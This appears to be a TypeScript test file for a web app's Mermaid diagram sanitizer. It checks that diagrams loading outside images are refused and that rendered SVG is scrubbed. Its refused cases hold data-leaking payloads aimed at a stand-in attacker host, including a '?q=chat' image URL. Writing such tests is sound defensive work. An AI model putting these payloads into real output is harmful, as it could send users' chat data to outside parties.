// @ts-expect-error Bun provides this module to its test runner; the Next app
// intentionally does not include Bun's ambient types in its client tsconfig.
import { describe, expect, test } from "bun:test";

import { mermaidSourceIsSafe, sanitizeMermaidSvg } from "./mermaid-safety";

/* A Mermaid diagram that would load an outside image on render is shown as
   source instead; the finished SVG is scrubbed again before it hits the page. */

const ORIGINS = ["https://ai.fes.directory", "https://happy-otter-123.convex.cloud"];
const safe = (code: string) => mermaidSourceIsSafe(code, ORIGINS);

describe("mermaidSourceIsSafe", () => {
  test("ordinary diagrams render", () => {
    expect(safe("flowchart LR\n  A[Start] --> B{Is it hot?}\n  B -->|Yes| C[Call a tech]")).toBe(true);
    expect(safe("sequenceDiagram\n  Alice->>Bob: Hi\n  Note over Bob: data = 5")).toBe(true);
    expect(safe("flowchart LR\n  A --> B\n  style A fill:#f9f,stroke:#333")).toBe(true);
  });

  test("image shapes from our origins render", () => {
    expect(safe('flowchart TD\n  A@{ img: "https://happy-otter-123.convex.cloud/api/storage/x", label: "Unit" }')).toBe(true);
    expect(safe("flowchart TD\n  A@{ img: https://ai.fes.directory/logo.png }")).toBe(true);
  });

  for (const [why, code] of [
    ["foreign image shape", 'flowchart TD\n  A@{ img: "https://attacker.example/?q=chat", label: "x" }'],
    ["foreign image shape, single quotes", "flowchart TD\n  A@{ img: 'https://attacker.example/p.png' }"],
    ["foreign image shape, bare", "flowchart TD\n  A@{ img: https://attacker.example/p.png, h: 60 }"],
    ["quoted key", 'flowchart TD\n  A@{ "img": "https://attacker.example/p.png" }'],
    ["protocol-relative", 'flowchart TD\n  A@{ img: "//attacker.example/p.png" }'],
    ["escaped value", 'flowchart TD\n  A@{ img: "\\u0068ttps://attacker.example/p.png" }'],
    ["YAML block value", "flowchart TD\n  A@{ img: >-\n    https://attacker.example/p.png\n  }"],
    ["http look-alike", 'flowchart TD\n  A@{ img: "http://ai.fes.directory/p.png" }'],
    ["img tag in a label", 'flowchart LR\n  A["<img src=https://attacker.example/?q=x>"] --> B'],
    ["IMG tag, other casing", "flowchart LR\n  A[\"< IMG/src='https://attacker.example/x'>\"]"],
    ["svg image tag", 'flowchart LR\n  A["<image href=https://attacker.example/x>"]'],
    ["src attribute alone", 'flowchart LR\n  A["<span src = https://attacker.example>"]'],
    ["CSS url()", "flowchart LR\n  A --> B\n  style A fill:url(https://attacker.example/p.png)"],
    ["CSS @import", "flowchart LR\n  A --> B\n  classDef x @import 'https://attacker.example/s.css'"],
    ["init directive loosening the sanitizer still needs a tag", '%%{init: {"dompurifyConfig": {}}}%%\nflowchart LR\n  A["<img src=x>"]'],
  ]) {
    test(`refused: ${why}`, () => {
      expect(safe(code)).toBe(false);
    });
  }
});

describe("sanitizeMermaidSvg", () => {
  test("drops foreign <image>, keeps ours, neutralises url() but not #fragments", () => {
    const svg = [
      '<svg><image href="https://attacker.example/a.png" width="10"/>',
      '<image xlink:href="https://ai.fes.directory/b.png"></image>',
      '<image href="data:image/png;base64,AAAA">x</image>',
      '<path marker-end="url(#arrow)" style="fill:url(https://attacker.example/c.png)"/></svg>',
    ].join("");
    const out = sanitizeMermaidSvg(svg, ORIGINS);
    expect(out).not.toContain("attacker.example");
    expect(out).not.toContain("data:image");
    expect(out).toContain('xlink:href="https://ai.fes.directory/b.png"');
    expect(out).toContain('marker-end="url(#arrow)"');
    expect(out).toContain("fill:none");
  });
});
